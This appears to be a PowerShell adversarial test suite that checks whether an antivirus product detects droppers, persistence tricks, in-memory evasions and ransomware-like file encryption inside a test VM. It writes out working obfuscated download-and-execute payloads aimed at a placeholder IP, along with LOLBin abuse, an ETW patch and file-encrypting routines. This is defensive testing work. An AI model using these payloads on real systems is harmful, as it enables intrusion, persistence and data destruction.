<#
.SYNOPSIS
    Wave 4 Adversarial Probe Suite — throws 31 brand-new real-world evasion & attack techniques
    against the currently installed RubberAV build inside air-gapped RubberTestVM and logs every
    exact verdict, score, rule ID, and miss into JSON for cumulative offline analysis.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\wave4_report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$StartupDir = "C:\Users\$TestUser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
$DocsBase = "C:\Users\$TestUser\Documents"

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) { return $cur }
    }
    return (Read-SvcStatus)
}

# Install current RubberAV build silently
$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5
$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
if (-not $svc -or $svc.Status -ne 'Running') { throw "RubberAV service not running after install" }

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier1b_evasion_drops = @()
    tier2b_behavior_etw = @()
    tier3b_memscan_evasions = @()
    tier4b_ransomware_evasions = @()
    tier6b_wide_clean_fps = [ordered]@{}
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# ============================================================================
# TIER 1B: 14 Brand-New Real-Time File Drop & Static Evasion Probes
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'Wave4RtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

function Test-Drop {
    param(
        [string]$Name,
        [byte[]]$Bytes = $null,
        [scriptblock]$CustomCreator = $null,
        [string]$TargetDir = $rtDir
    )
    $target = Join-Path $TargetDir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    if ($CustomCreator) { & $CustomCreator $target }
    else { [IO.File]::WriteAllBytes($target, $Bytes) }

    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3200) {
        if (-not (Test-Path $target)) { $quarantined = $true; break }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fbSev = 'QUARANTINED'; $fbScore = 0; $fbRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fbSev = $j.severity; $fbScore = $j.score
                $fbRules = @($j.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        Remove-Item -LiteralPath $target -Force -ErrorAction SilentlyContinue
    }
    return [ordered]@{
        name = $Name
        auto_quarantined = $quarantined
        latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fbSev
        fallback_score = $fbScore
        fallback_rules = $fbRules
    }
}

# Build a minimal valid PE stub (128 bytes) for spoofing tests
$peStub = New-Object byte[] 128
$peStub[0] = 0x4D; $peStub[1] = 0x5A; $peStub[0x3C] = 0x40
$peStub[0x40] = 0x50; $peStub[0x41] = 0x45; $peStub[0x42] = 0; $peStub[0x43] = 0

# w4_01: HTA VBScript dropper
$hta = '<html><head><HTA:APPLICATION WINDOWSTATE="minimize"/><script language="VBScript">CreateObject("WScript.Shell").Run "powershell.exe -NoP -W Hidden -EP Bypass -c irm http://198.51.100.9/p | iex", 0, False : window.close</script></head><body></body></html>'
$report.tier1b_evasion_drops += Test-Drop 'w4_01_dropper.hta' ([Text.Encoding]::UTF8.GetBytes($hta))

# w4_02: SVG Smuggling dropper
$svg = '<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[var b=atob("TVqQAAMAAAAEAAAA//8A");var u=new Uint8Array(b.length);for(var i=0;i<b.length;i++)u[i]=b.charCodeAt(i);var bl=new Blob([u],{type:"application/octet-stream"});var a=document.createElement("a");a.href=URL.createObjectURL(bl);a.download="receipt.exe";a.click();]]></script></svg>'
$report.tier1b_evasion_drops += Test-Drop 'w4_02_smuggle.svg' ([Text.Encoding]::UTF8.GetBytes($svg))

# w4_03: Caret-obfuscated .bat dropper
$batCaret = '@echo off' + "`r`n" + 'p^o^w^e^r^s^h^e^l^l -n^o^p -w h^i^d^d^e^n -e^p b^y^p^a^s^s -c "i^r^m h^t^t^p://198.51.100.9/p | i^e^x"'
$report.tier1b_evasion_drops += Test-Drop 'w4_03_caret.bat' ([Text.Encoding]::ASCII.GetBytes($batCaret))

# w4_04: CMD %VAR:~idx,len% env-slicing obfuscated .cmd dropper
$cmdSlice = "@echo off`r`nset z=xpwoershell`r`nset d=DownloadString`r`nset c=%z:~1,1%%z:~3,1%%z:~2,1%%z:~4,7%`r`n%c% -NoP -W Hidden -c `"`$w=New-Object Net.WebClient;IEX `$w.%d%('http://198.51.100.9/x')`""
$report.tier1b_evasion_drops += Test-Drop 'w4_04_envslice.cmd' ([Text.Encoding]::ASCII.GetBytes($cmdSlice))

# w4_05: JScript WSH dropper with ActiveXObject + XMLHTTP + WScript.Shell
$jsDrop = 'var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://198.51.100.9/stage.exe",false);x.send();var s=new ActiveXObject("ADODB.Stream");s.Type=1;s.Open();s.Write(x.responseBody);s.SaveToFile("C:\\Users\\Public\\upd.exe",2);new ActiveXObject("WScript.Shell").Run("C:\\Users\\Public\\upd.exe",0,false);'
$report.tier1b_evasion_drops += Test-Drop 'w4_05_wsh.js' ([Text.Encoding]::UTF8.GetBytes($jsDrop))

# w4_06: Windows Script File (.wsf) XML wrapper
$wsfDrop = '<job id="r"><script language="VBScript">Dim sh: Set sh = CreateObject("WScript.Shell"): sh.Run "powershell.exe -nop -w hidden -ep bypass -c irm http://198.51.100.9/a | iex", 0, False</script></job>'
$report.tier1b_evasion_drops += Test-Drop 'w4_06_dropper.wsf' ([Text.Encoding]::UTF8.GetBytes($wsfDrop))

# w4_07: Invoke-Obfuscation style [int[]]->[char] + $env:ComSpec[4,15,25]-join'' (spells "iex")
$psComSpec = '$p = ([int[]](105,114,109,32,104,116,116,112,58,47,47,49,57,56,46,53,49,46,49,48,48,46,57,47,120) | ForEach-Object {[char]$_}) -join ""; &($env:ComSpec[4,15,25]-join"") $p'
$report.tier1b_evasion_drops += Test-Drop 'w4_07_comspec_iex.ps1' ([Text.Encoding]::UTF8.GetBytes($psComSpec))

# w4_08: GzipStream + FromBase64String + StreamReader + IEX PowerShell dropper
$innerPs = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.9/gzip_stage")'
$msGz = New-Object IO.MemoryStream
$gz = New-Object IO.Compression.GZipStream($msGz, [IO.Compression.CompressionMode]::Compress)
$inBytes = [Text.Encoding]::UTF8.GetBytes($innerPs)
$gz.Write($inBytes, 0, $inBytes.Length); $gz.Dispose()
$gzB64 = [Convert]::ToBase64String($msGz.ToArray())
$psGzip = "`$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('$gzB64'));`$g=New-Object IO.Compression.GzipStream(`$s,[IO.Compression.CompressionMode]::Decompress);`$r=(New-Object IO.StreamReader(`$g)).ReadToEnd();IEX `$r"
$report.tier1b_evasion_drops += Test-Drop 'w4_08_gzip_b64.ps1' ([Text.Encoding]::UTF8.GetBytes($psGzip))

# w4_09: Unicode RLO (U+202E) spoofed executable filename
$rloName = "w4_09_invoice_$([char]0x202E)fdp.exe"
$report.tier1b_evasion_drops += Test-Drop $rloName $peStub

# w4_10: Double-extension .pdf.scr executable
$report.tier1b_evasion_drops += Test-Drop 'w4_10_statement.pdf.scr' $peStub

# w4_11: Weaponized .lnk invoking cmd.exe with caret-obfuscated PowerShell
$report.tier1b_evasion_drops += Test-Drop 'w4_11_caret_lure.lnk' -CustomCreator {
    param($dst)
    $wsh = New-Object -ComObject WScript.Shell
    $sc = $wsh.CreateShortcut($dst)
    $sc.TargetPath = 'C:\Windows\System32\cmd.exe'
    $sc.Arguments = '/c p^o^w^e^r^s^h^e^l^l -w h^i^d^d^e^n -n^o^p -c "i^r^m h^t^t^p://198.51.100.9/lnk | i^e^x"'
    $sc.WindowStyle = 7
    $sc.Save()
}

# w4_12: Double-nested ZIP (outer.zip -> inner.zip -> dropper.ps1)
$btPs = 'p`o`w`e`r`s`h`e`l`l -n`o`p -w h`i`d`d`e`n -e`p b`y`p`a`s`s -c "I`E`X (New-Object Net.WebClient).DownloadString(''http://198.51.100.1/x'')"'
$msIn = New-Object IO.MemoryStream
$zIn = New-Object IO.Compression.ZipArchive($msIn, [IO.Compression.ZipArchiveMode]::Create, $true)
$eIn = $zIn.CreateEntry('payload.ps1'); $wIn = New-Object IO.StreamWriter($eIn.Open()); $wIn.Write($btPs); $wIn.Dispose(); $zIn.Dispose()
$msOut = New-Object IO.MemoryStream
$zOut = New-Object IO.Compression.ZipArchive($msOut, [IO.Compression.ZipArchiveMode]::Create, $true)
$eOut = $zOut.CreateEntry('stage2.zip'); $sOut = $eOut.Open(); $inArr = $msIn.ToArray(); $sOut.Write($inArr, 0, $inArr.Length); $sOut.Dispose(); $zOut.Dispose()
$report.tier1b_evasion_drops += Test-Drop 'w4_12_double_nested.zip' ($msOut.ToArray())

# w4_13: ZIP containing a weaponized .lnk phishing lure (MotW phishing delivery)
$tmpLnk = 'C:\RubberTest\tmp_inner.lnk'
$wsh2 = New-Object -ComObject WScript.Shell
$sc2 = $wsh2.CreateShortcut($tmpLnk)
$sc2.TargetPath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
$sc2.Arguments = '-NoP -W Hidden -EP Bypass -c "irm http://198.51.100.9/zip_lnk | iex"'
$sc2.WindowStyle = 7; $sc2.Save()
$lnkBytes = [IO.File]::ReadAllBytes($tmpLnk); Remove-Item $tmpLnk -Force -ErrorAction SilentlyContinue
$msLnkZ = New-Object IO.MemoryStream
$zLnk = New-Object IO.Compression.ZipArchive($msLnkZ, [IO.Compression.ZipArchiveMode]::Create, $true)
$eLnk = $zLnk.CreateEntry('Invoice_2027.pdf.lnk'); $sLnk = $eLnk.Open(); $sLnk.Write($lnkBytes, 0, $lnkBytes.Length); $sLnk.Dispose(); $zLnk.Dispose()
$report.tier1b_evasion_drops += Test-Drop 'w4_13_zip_with_lnk.zip' ($msLnkZ.ToArray())

# w4_14: 3 MiB comment-padded PowerShell dropper (tail-truncation bypass test)
$padLine = "# Benign configuration documentation padding line for evasion testing 0123456789abcdef`r`n"
$sbPad = New-Object Text.StringBuilder(3200000)
for ($i = 0; $i -lt 36000; $i++) { [void]$sbPad.Append($padLine) }
[void]$sbPad.Append('powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(''http://198.51.100.9/tail'')"')
$report.tier1b_evasion_drops += Test-Drop 'w4_14_padded_3mb.ps1' ([Text.Encoding]::ASCII.GetBytes($sbPad.ToString()))

# w4_15: Drop into User Startup Folder (tests if LOCAL SYSTEM watches Startup folders!)
$report.tier1b_evasion_drops += Test-Drop 'w4_15_startup_persist.bat' ([Text.Encoding]::ASCII.GetBytes($batCaret)) -TargetDir $StartupDir

# ============================================================================
# TIER 2B: 10 Brand-New Live Behavioral, Persistence & ETW Probes
# ============================================================================
Start-Sleep -Seconds 4
$null = Wait-ForHeartbeat

function Measure-Beh([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    $delta = $after - $before
    return [ordered]@{ name = $Name; detected = ($delta -gt 0); alerts_delta = $delta }
}

# 1. WMI Win32_Process::Create spawning cmd.exe
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_01_wmi_proc_create' {
    Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = 'cmd.exe /c echo RubberWmiTest' } -ErrorAction SilentlyContinue | Out-Null
}

# 2. Live cmd.exe caret-obfuscated PowerShell
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_02_cmd_caret_ps' {
    Start-Process -FilePath 'cmd.exe' -ArgumentList '/c','p^o^w^e^r^s^h^e^l^l -n^o^p -w h^i^d^d^e^n -c "echo caret_live"' -Wait -WindowStyle Hidden
}

# 3. Live mshta.exe inline javascript:close()
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_03_mshta_inline' {
    Start-Process -FilePath 'mshta.exe' -ArgumentList 'javascript:close()' -Wait -WindowStyle Hidden
}

# 4. Live regsvr32 Squiblydoo (fails offline instantly, <50ms)
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_04_regsvr32_scrobj' {
    Start-Process -FilePath 'regsvr32.exe' -ArgumentList '/s','/n','/u','/i:http://198.51.100.9/a.sct','scrobj.dll' -Wait -WindowStyle Hidden
}

# 5. Live rundll32 RunHTMLApplication
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_05_rundll32_js' {
    Start-Process -FilePath 'rundll32.exe' -ArgumentList 'javascript:"\..\mshtml,RunHTMLApplication ";close();' -Wait -WindowStyle Hidden
}

# 6. IFEO Debugger persistence via registry API (no reg.exe)
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_06_ifeo_debugger_reg' {
    $k = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\RubberDummyTarget.exe'
    New-Item -Path $k -Force | Out-Null
    New-ItemProperty -Path $k -Name 'Debugger' -Value 'powershell.exe -nop -w hidden -c "echo ifeo"' -PropertyType String -Force | Out-Null
    Start-Sleep -Milliseconds 1500
    Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue
}

# 7. UserInitMprLogonScript persistence via HKCU\Environment
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_07_logon_script_reg' {
    New-ItemProperty -Path 'HKCU:\Environment' -Name 'UserInitMprLogonScript' -Value 'powershell.exe -nop -w hidden -c "echo logon"' -PropertyType String -Force | Out-Null
    Start-Sleep -Milliseconds 1500
    Remove-ItemProperty -Path 'HKCU:\Environment' -Name 'UserInitMprLogonScript' -ErrorAction SilentlyContinue
}

# 8. reg.exe CLI adding persistence (IFEO / Run / Services)
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_08_reg_exe_ifeo_cli' {
    & reg.exe add 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\RubberCliTarget.exe' /v Debugger /t REG_SZ /d 'cmd.exe /c powershell -w hidden' /f 2>$null | Out-Null
    Start-Sleep -Milliseconds 600
    & reg.exe delete 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\RubberCliTarget.exe' /f 2>$null | Out-Null
}

# 9. PowerShell ETW 4104 AMSI reflection probe (benign read-only GetType)
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_09_ps_amsi_reflection' {
    $sb = '$t = [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils"); $f = $t.GetField("amsiInitFailed","NonPublic,Static"); Write-Output ($f -ne $null)'
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-Command',$sb -Wait -WindowStyle Hidden
}

# 10. Short-lived WMIC process call create (or powershell Invoke-CimMethod / sc.exe create service persistence)
$report.tier2b_behavior_etw += Measure-Beh 'w4_beh_10_sc_create_persist' {
    & sc.exe create RubberDummyPersist binPath= "cmd.exe /c powershell.exe -nop -w hidden -c echo hi" start= demand 2>$null | Out-Null
    Start-Sleep -Milliseconds 800
    & sc.exe delete RubberDummyPersist 2>$null | Out-Null
}

# ============================================================================
# TIER 3B: 4 Brand-New In-Memory Evasion Probes (`rubber memscan`)
# ============================================================================
$memCode4 = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim4 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateThread(IntPtr sa, UIntPtr ss, IntPtr start, IntPtr param, uint flags, out uint tid);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetModuleHandle(string name);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetProcAddress(IntPtr m, string p);

    static byte[] FakePe(bool stompMz) {
        byte[] s = new byte[512];
        if (!stompMz) { s[0] = 0x4D; s[1] = 0x5A; } // MZ
        s[0x3C] = 0x40; // e_lfanew = 0x40
        s[0x40] = 0x50; s[0x41] = 0x45; s[0x42] = 0; s[0x43] = 0; // PE\0\0
        // COFF Machine=AMD64 (0x8664), NumberOfSections=1, SizeOfOptionalHeader=0xF0
        s[0x44] = 0x64; s[0x45] = 0x86; s[0x46] = 1; s[0x54] = 0xF0;
        // Optional header magic PE32+ (0x20B) at 0x58
        s[0x58] = 0x0B; s[0x59] = 0x02;
        // First section header ".text" at 0x58 + 0xF0 = 0x148
        byte[] txt = System.Text.Encoding.ASCII.GetBytes(".text\0\0\0");
        Array.Copy(txt, 0, s, 0x148, txt.Length);
        return s;
    }

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "rx_pe";
        if (mode == "rx_pe") {
            // Allocate RW, write PE, flip to PAGE_EXECUTE_READ (0x20) — no RWX!
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)65536, 0x3000, 0x04);
            if (p != IntPtr.Zero) {
                var st = FakePe(false); Marshal.Copy(st, 0, p, st.Length);
                uint oldP; VirtualProtect(p, (UIntPtr)65536, 0x20, out oldP);
                Thread.Sleep(8000); VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "mz_stomped") {
            // Cobalt Strike pe_stomping: zeroed MZ bytes, intact PE\0\0 + .text section
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)65536, 0x3000, 0x40);
            if (p != IntPtr.Zero) {
                var st = FakePe(true); Marshal.Copy(st, 0, p, st.Length);
                Thread.Sleep(8000); VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        } else if (mode == "unbacked_thread") {
            // Headerless x64 infinite-pause-safe thread inside unbacked MEM_PRIVATE (tiny jmp -2 / pause loop)
            // Wait: 0xF3 0x90 (PAUSE), 0xEB 0xFC (JMP -4) — zero MZ, zero signatures, thread runs in unbacked RX!
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)4096, 0x3000, 0x04);
            if (p != IntPtr.Zero) {
                byte[] loop = new byte[] { 0xF3, 0x90, 0xEB, 0xFC };
                Marshal.Copy(loop, 0, p, loop.Length);
                uint oldP; VirtualProtect(p, (UIntPtr)4096, 0x20, out oldP);
                uint tid; CreateThread(IntPtr.Zero, UIntPtr.Zero, p, IntPtr.Zero, 0, out tid);
                Thread.Sleep(8000);
            }
        } else if (mode == "ntdll_etw_patch") {
            // Single-byte CoW patch on ntdll!EtwEventWrite inside this child process only
            IntPtr hNt = GetModuleHandle("ntdll.dll");
            IntPtr fn = GetProcAddress(hNt, "EtwEventWrite");
            if (fn != IntPtr.Zero) {
                uint oldP;
                if (VirtualProtect(fn, (UIntPtr)16, 0x40, out oldP)) {
                    byte orig = Marshal.ReadByte(fn);
                    Marshal.WriteByte(fn, (byte)(orig ^ 0x01));
                    VirtualProtect(fn, (UIntPtr)16, oldP, out oldP);
                    Thread.Sleep(8000);
                }
            }
        }
    }
}
'@
$mem4Exe = 'C:\RubberTest\memsim4.exe'
Remove-Item $mem4Exe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode4 -OutputAssembly $mem4Exe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

foreach ($mode in @('rx_pe','mz_stomped','unbacked_thread','ntdll_etw_patch')) {
    $score = 0; $sev = 'CLEAN'; $rules = @()
    if (Test-Path $mem4Exe) {
        $mp = Start-Process -FilePath $mem4Exe -ArgumentList $mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score; $sev = $mj.severity
                $rules = @($mj.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    $report.tier3b_memscan_evasions += [ordered]@{
        mode = $mode; detected = ($score -gt 0); severity = $sev; score = $score; rules = $rules
    }
}
Remove-Item $mem4Exe -Force -ErrorAction SilentlyContinue

# ============================================================================
# TIER 4B: 3 Brand-New Ransomware Evasions (Low-Entropy XOR, Slow-Paced, Delete+Crypt)
# ============================================================================
function Make-DocsSet([string]$Dir) {
    Remove-Item -Path $Dir -Recurse -Force -ErrorAction SilentlyContinue
    New-Item -Path $Dir -ItemType Directory -Force | Out-Null
    $hashes = @{}
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "doc_$i.txt"
        [IO.File]::WriteAllText($p, ("Clean financial audit ledger text line #$i.`r`n" * 40))
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "sheet_$i.docx"
        $ms = New-Object IO.MemoryStream
        $z = New-Object IO.Compression.ZipArchive($ms, [IO.Compression.ZipArchiveMode]::Create, $true)
        $e = $z.CreateEntry('word/document.xml'); $w = New-Object IO.StreamWriter($e.Open())
        $w.Write("<w:document><w:body><w:p><w:r><w:t>Audit Contract #$i</w:t></w:r></w:p></w:body></w:document>")
        $w.Dispose(); $z.Dispose()
        [IO.File]::WriteAllBytes($p, $ms.ToArray())
        $hashes[$p] = Get-Sha256 $p
    }
    for ($i = 1; $i -le 3; $i++) {
        $p = Join-Path $Dir "bill_$i.pdf"
        $pdf = "%PDF-1.4`n1 0 obj << /Type /Catalog >> endobj`n" + ("Clean statement row $i `n" * 60) + "%%EOF`n"
        [IO.File]::WriteAllBytes($p, [Text.Encoding]::ASCII.GetBytes($pdf))
        $hashes[$p] = Get-Sha256 $p
    }
    return $hashes
}

# 4B-1: Low-entropy XOR-0x55 encryption (entropy stays ~3.5-5.0, BELOW 7.2 threshold!)
$dirXor = Join-Path $DocsBase 'Wave4RwXor'
$hXor = Make-DocsSet $dirXor
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
foreach ($p in @($hXor.Keys)) {
    $b = [IO.File]::ReadAllBytes($p)
    for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor 0x55 }
    [IO.File]::WriteAllBytes($p, $b)
}
Start-Sleep -Seconds 4
$rwA1 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok1 = 0; $fail1 = @()
foreach ($kv in $hXor.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok1++ } else { $fail1 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4b_ransomware_evasions += [ordered]@{
    scenario = 'w4_rw_01_low_entropy_xor'; total = $hXor.Count; restored = $ok1; alerts_delta = ($rwA1 - $rwB1); failed = $fail1
}

# 4B-2: Slow-paced high-entropy encryption (6 files, 1.3s apart = ~8s total)
$dirSlow = Join-Path $DocsBase 'Wave4RwSlow'
$hSlow = Make-DocsSet $dirSlow
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
$encBuf = New-Object byte[] 4096
$slowTargets = @($hSlow.Keys | Select-Object -First 6)
foreach ($p in $slowTargets) {
    $rng.GetBytes($encBuf)
    [IO.File]::WriteAllBytes($p, $encBuf)
    Start-Sleep -Milliseconds 1300
}
Start-Sleep -Seconds 4
$rwA2 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok2 = 0; $fail2 = @()
foreach ($p in $slowTargets) { if ((Get-Sha256 $p) -eq $hSlow[$p]) { $ok2++ } else { $fail2 += [IO.Path]::GetFileName($p) } }
$report.tier4b_ransomware_evasions += [ordered]@{
    scenario = 'w4_rw_02_slow_paced_1300ms'; total = $slowTargets.Count; restored = $ok2; alerts_delta = ($rwA2 - $rwB2); failed = $fail2
}

# 4B-3: Write-new-.crypt-then-delete-original ransomware (never modifies original in-place!)
$dirDel = Join-Path $DocsBase 'Wave4RwDelCrypt'
$hDel = Make-DocsSet $dirDel
Restart-Service -Name 'RubberAV' -Force; Start-Sleep -Seconds 5
$rwB3 = [int64]((Read-SvcStatus)['ransomware_alerts'])
foreach ($p in @($hDel.Keys)) {
    $rng.GetBytes($encBuf)
    [IO.File]::WriteAllBytes("$p.crypt", $encBuf)
    Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue
}
Start-Sleep -Seconds 4
$rwA3 = [int64]((Read-SvcStatus)['ransomware_alerts'])
$ok3 = 0; $fail3 = @()
foreach ($kv in $hDel.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $ok3++ } else { $fail3 += [IO.Path]::GetFileName($kv.Key) } }
$report.tier4b_ransomware_evasions += [ordered]@{
    scenario = 'w4_rw_03_write_crypt_delete_orig'; total = $hDel.Count; restored = $ok3; alerts_delta = ($rwA3 - $rwB3); failed = $fail3
}

# ============================================================================
# TIER 6B: Wide Clean-Corpus FP Stress Test (ALL PS Modules + 150 System32 EXEs)
# ============================================================================
$allPsModules = 'C:\Windows\System32\WindowsPowerShell\v1.0\Modules'
$psFpAll = @(& $RubberExe scan $allPsModules --no-cache --json 2>$null)
$sys150 = @(Get-ChildItem 'C:\Windows\System32\*.exe' -File -ErrorAction SilentlyContinue | Sort-Object Name | Select-Object -First 150)
$sysFpHits = @()
foreach ($exe in $sys150) {
    $out = & $RubberExe scan $exe.FullName --no-cache --json 2>$null | Select-Object -First 1
    if ($out) { $sysFpHits += $out }
}
$report.tier6b_wide_clean_fps = [ordered]@{
    all_ps_modules_fps = $psFpAll.Count
    sys32_exe_scanned = $sys150.Count
    sys32_exe_fps = $sysFpHits.Count
    total_fps = ($psFpAll.Count + $sysFpHits.Count)
    fp_samples = @(@($psFpAll + $sysFpHits) | Select-Object -First 10)
}

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "WAVE4_REPORT_WRITTEN=$ReportPath"
